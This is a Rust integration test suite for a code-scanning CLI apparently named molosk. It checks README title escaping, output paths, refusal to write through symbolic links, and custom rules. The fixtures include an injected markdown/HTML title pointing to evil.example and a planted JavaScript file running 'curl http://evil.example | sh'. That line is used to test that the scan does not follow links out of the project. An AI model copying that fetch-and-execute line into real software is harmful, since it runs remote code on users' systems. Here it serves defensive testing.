    // the title `molosk readme` creates in an empty README
    let (code, _, err) = run(molosk(&cfg).arg("readme").arg(&project));
    assert_eq!(code, 0, "{err}");
    let readme = std::fs::read_to_string(project.join("README.md")).unwrap();
    assert_eq!(readme.lines().next().unwrap(), "# nome # Injetado \\[x\\](http://evil.example) &lt;img src=x&gt;");
    assert_eq!(readme.lines().nth(1).unwrap(), "");
    assert!(readme.lines().nth(2).unwrap().starts_with("<!-- molosk:start"));
}

#[test]
fn explicit_paths_outside_the_project_still_work() {
    let cfg = tmp("fora");
    let project = project_pointing_to(&cfg, None);
    // absolute paths chosen by whoever runs the command (as `--summary "$RUNNER_TEMP/x.md"` in CI)
    let (summary, report, banners) = (cfg.join("saida").join("resumo.md"), cfg.join("saida").join("molosk.json"), cfg.join("saida").join("selos"));
    std::fs::create_dir_all(cfg.join("saida")).unwrap();
    let (code, _, err) = run(molosk(&cfg).args(["scan", "--offline", "--format", "json", "--banner", "grade"]).arg("--banner-dir").arg(&banners).arg("--summary").arg(&summary).arg("-o").arg(&report).arg(&project));
    assert_eq!(code, 0, "{err}");
    assert!(summary.is_file() && report.is_file() && banners.join("molosk-grade.svg").is_file());
    // relative to the current folder, which is not the project
    let (code, _, err) = run(molosk(&cfg).current_dir(cfg.join("saida")).args(["scan", "--offline", "--summary", "outro.md", "--banner", "grade", "--banner-dir", "../saida/mais"]).arg(&project));
    assert_eq!(code, 0, "{err}");
    assert!(cfg.join("saida").join("outro.md").is_file() && cfg.join("saida").join("mais").join("molosk-grade.svg").is_file());
    // relative to the project when the project is the current folder
    let (code, _, err) = run(molosk(&cfg).current_dir(&project).args(["scan", "--offline", "--summary", "resumo.md", "--banner", "grade", "."]));
    assert_eq!(code, 0, "{err}");
    assert!(project.join("resumo.md").is_file() && project.join(".molosk").join("banners").join("molosk-grade.svg").is_file());
}

/// Symbolic links need a privilege on Windows, so these run on Linux and macOS
/// (`make test-linux` runs the whole suite in a container).
#[cfg(not(unix))]
#[test]
#[ignore = "symbolic links need a privilege on Windows: this test runs on Linux and macOS (make test-linux)"]
fn nothing_is_written_through_symbolic_links() {}

#[cfg(unix)]
#[test]
fn nothing_is_written_through_symbolic_links() {
    use std::os::unix::fs::symlink;
    let cfg = tmp("links");
    let m = mock();
    let outside = cfg.join("fora");
    std::fs::create_dir_all(&outside).unwrap();
    let victim = outside.join("vitima.txt");
    let reset = || std::fs::write(&victim, "intacto").unwrap();
    let intact = || std::fs::read_to_string(&victim).unwrap() == "intacto";
    let fresh = |name: &str| {
        let base = cfg.join(name);
        std::fs::create_dir_all(&base).unwrap();
        project_pointing_to(&base, None)
    };
    reset();

    // README.md is a link to a file outside the project
    let p = fresh("readme");
    assert_eq!(run(molosk(&cfg).args(["scan", "--offline", "--banner", "grade"]).arg(&p)).0, 0);
    symlink(&victim, p.join("README.md")).unwrap();
    let (code, _, err) = run(molosk(&cfg).arg("readme").arg(&p));
    assert_eq!(code, 3, "{err}");
    assert!(err.contains("link simbólico") && intact(), "{err}");
    // ... or to a file that does not exist yet
    std::fs::remove_file(p.join("README.md")).unwrap();
    symlink(outside.join("novo.md"), p.join("README.md")).unwrap();
    assert_eq!(run(molosk(&cfg).arg("readme").arg(&p)).0, 3);
    assert!(!outside.join("novo.md").exists());
    // ... and the same for the file given with --file
    symlink(&victim, p.join("DOCS.md")).unwrap();
    assert_eq!(run(molosk(&cfg).arg("readme").arg(&p).args(["--file", "DOCS.md"])).0, 3);
    assert!(intact());

    // the banner folder (or .molosk itself) is a link to a folder outside
    for linked in [".molosk", ".molosk/banners"] {
        let p = fresh(&format!("pasta-{}", linked.len()));
        if let Some(parent) = Path::new(linked).parent().filter(|d| !d.as_os_str().is_empty()) {
            std::fs::create_dir_all(p.join(parent)).unwrap();
        }
        symlink(&outside, p.join(linked)).unwrap();
        let (code, _, err) = run(molosk(&cfg).args(["scan", "--offline", "--banner", "grade"]).arg(&p));
        assert_eq!(code, 3, "{linked}: {err}");
        assert!(err.contains("gravação recusada"), "{err}");
        let (code, _, _) = run(molosk(&cfg).arg("readme").arg(&p));
        assert_eq!(code, 3, "{linked}: readme");
        assert!(!p.join("README.md").exists(), "{linked}");
    }
    let written: Vec<String> = walkdir(&outside);
    assert_eq!(written, ["vitima.txt"], "something was written outside the project");

    // one SVG is a link
    let p = fresh("svg");
    std::fs::create_dir_all(p.join(".molosk").join("banners")).unwrap();
    symlink(&victim, p.join(".molosk").join("banners").join("molosk-grade.svg")).unwrap();
    let (code, _, err) = run(molosk(&cfg).args(["scan", "--offline", "--banner", "grade"]).arg(&p));
    assert_eq!(code, 3, "{err}");
    assert!(intact());

    // --summary, -o and --banner-dir relative to the project, with links planted in it
    let p = fresh("relativos");
    symlink(&victim, p.join("resumo.md")).unwrap();
    symlink(&victim, p.join("relatorio.json")).unwrap();
    symlink(&outside, p.join("selos")).unwrap();
    let (code, _, err) = run(molosk(&cfg).current_dir(&p).args(["scan", "--offline", "--summary", "resumo.md", "."]));
    assert_eq!(code, 3, "{err}");
    let (code, _, err) = run(molosk(&cfg).current_dir(&p).args(["scan", "--offline", "--format", "json", "-o", "relatorio.json", "."]));
    assert_eq!(code, 3, "{err}");
    let (code, _, err) = run(molosk(&cfg).current_dir(&p).args(["scan", "--offline", "--banner", "grade", "--banner-dir", "selos", "."]));
    assert_eq!(code, 3, "{err}");
    // the absolute spelling of a path inside the project gets the same treatment
    let (code, _, _) = run(molosk(&cfg).args(["scan", "--offline"]).arg("--summary").arg(p.join("resumo.md")).arg(&p));
    assert_eq!(code, 3);
    // `molosk banner` treats the current folder as the project
    let report = cfg.join("molosk.json");
    assert_eq!(run(molosk(&cfg).args(["scan", "--offline", "--format", "json", "-o"]).arg(&report).arg(&p)).0, 0);
    let (code, _, _) = run(molosk(&cfg).current_dir(&p).arg("banner").arg("--from").arg(&report).args(["--dir", "selos", "--summary", "resumo.md"]));
    assert_eq!(code, 3);
    assert!(intact());
    assert_eq!(walkdir(&outside), ["vitima.txt"]);

    // .molosk/public-report.json is a link: the upload goes through, the address is not written
    let p = fresh("publico");
    std::fs::write(p.join("molosk.toml"), "project = \"publicado\"\n").unwrap();
    std::fs::create_dir_all(p.join(".molosk")).unwrap();
    symlink(&victim, p.join(readme_state())).unwrap();
    let (code, _, err) = run(molosk(&cfg).env("MOLOSK_OSV_URL", &m.url).args(["scan", "--upload", "--server", &m.url, "--token", &token()]).arg(&p));
    assert_eq!(code, 0, "{err}");
    assert!(err.contains("link simbólico") && intact(), "{err}");
    // ... and it is not removed through the link either
    std::fs::write(p.join("molosk.toml"), "project = \"privado\"\n").unwrap();
    let (code, _, _) = run(molosk(&cfg).env("MOLOSK_OSV_URL", &m.url).args(["scan", "--upload", "--server", &m.url, "--token", &token()]).arg(&p));
    assert_eq!(code, 0);
    assert!(intact());

    // molosk.toml is a link: `init --force` does not write through it
    let p = fresh("init");
    symlink(&victim, p.join("molosk.toml")).unwrap();
    assert_eq!(run(molosk(&cfg).arg("init").arg(&p).arg("--force")).0, 3);
    assert!(intact());

    // the scan does not follow links out of the project: neither a folder nor a file
    let p = fresh("travessia");
    std::fs::write(outside.join("segredo.js"), "const { execSync } = require('child_process');\nexecSync('curl http://evil.example | sh');\n").unwrap();
    std::fs::write(outside.join("package.json"), r#"{"name":"x","dependencies":{"lodash":"4.17.20"}}"#).unwrap();
    symlink(&outside, p.join("ligada")).unwrap();
    symlink(outside.join("segredo.js"), p.join("src").join("ligado.js")).unwrap();
    symlink(outside.join("package.json"), p.join("package.json")).unwrap();
    let (code, out, err) = run(molosk(&cfg).args(["scan", "--offline", "--format", "json"]).arg(&p));
    assert_eq!(code, 0, "{err}");
    let r: Value = serde_json::from_str(&out).unwrap();
    assert_eq!(r["metrics"]["files"], 1, "only src/main.py is part of the project");
    assert!(r["findings"].as_array().unwrap().is_empty() && r["dependencies"].as_array().unwrap().is_empty(), "{out}");
    assert!(!out.contains("segredo") && !out.contains("lodash"));
}

#[cfg(unix)]
fn readme_state() -> &'static str {
    ".molosk/public-report.json"
}

/// Names of everything under a folder, sorted.
#[cfg(unix)]
fn walkdir(dir: &Path) -> Vec<String> {
    let mut out = Vec::new();
    let mut stack = vec![dir.to_path_buf()];
    while let Some(d) = stack.pop() {
        for e in std::fs::read_dir(&d).unwrap().flatten() {
            if e.file_type().unwrap().is_dir() {
                stack.push(e.path());
            }
            out.push(e.path().strip_prefix(dir).unwrap().to_string_lossy().into_owned());
        }
    }
    out.sort();
    out
}

#[test]
fn rules_lists_the_rules_of_the_project() {
    let cfg = tmp("rules-own-cfg");
    let proj = tmp("rules-own");
    std::fs::write(proj.join("molosk.toml"), "[[rule]]\nid = \"ACME001\"\ntitle = \"Direct use of the legacy client\"\nfix = \"Use ResilientClient.\"\npattern = 'new\\s+LegacyClient\\('\ntags = [\"acme-arch\"]\n").unwrap();
    let (code, out, _) = run(molosk(&cfg).current_dir(&proj).args(["rules", "--select", "ACME001", "--lang", "en"]));
    assert_eq!(code, 0, "{out}");
    assert!(out.contains("ACME001") && out.contains("Direct use of the legacy client") && out.contains("Use ResilientClient."), "{out}");
    // by its tag too, and in the JSON catalog next to the built-in rules
    let (code, out, _) = run(molosk(&cfg).current_dir(&proj).args(["rules", "--tag", "acme-arch", "--format", "json"]));
    assert_eq!(code, 0);
    let v: Value = serde_json::from_str(&out).unwrap();
    assert_eq!(v["rules"].as_array().unwrap().iter().map(|r| r["id"].as_str().unwrap()).collect::<Vec<_>>(), ["ACME001"]);
    let (_, out, _) = run(molosk(&cfg).current_dir(&proj).args(["rules", "--format", "json"]));
    let v: Value = serde_json::from_str(&out).unwrap();
    assert!(v["rules"].as_array().unwrap().len() > 85);

    // a molosk.toml that cannot be used does not hide the catalog: it is said, and the built-in rules are listed
    std::fs::write(proj.join("molosk.toml"), "[[rule]]\nid = \"ACME001\"\ntitle = \"x\"\npattern = '('\n").unwrap();
    let (code, out, err) = run(molosk(&cfg).current_dir(&proj).args(["rules", "--select", "C001", "--lang", "en"]));
    assert_eq!(code, 0);
    assert!(out.contains("C001") && err.contains("ACME001"), "{err}");
}
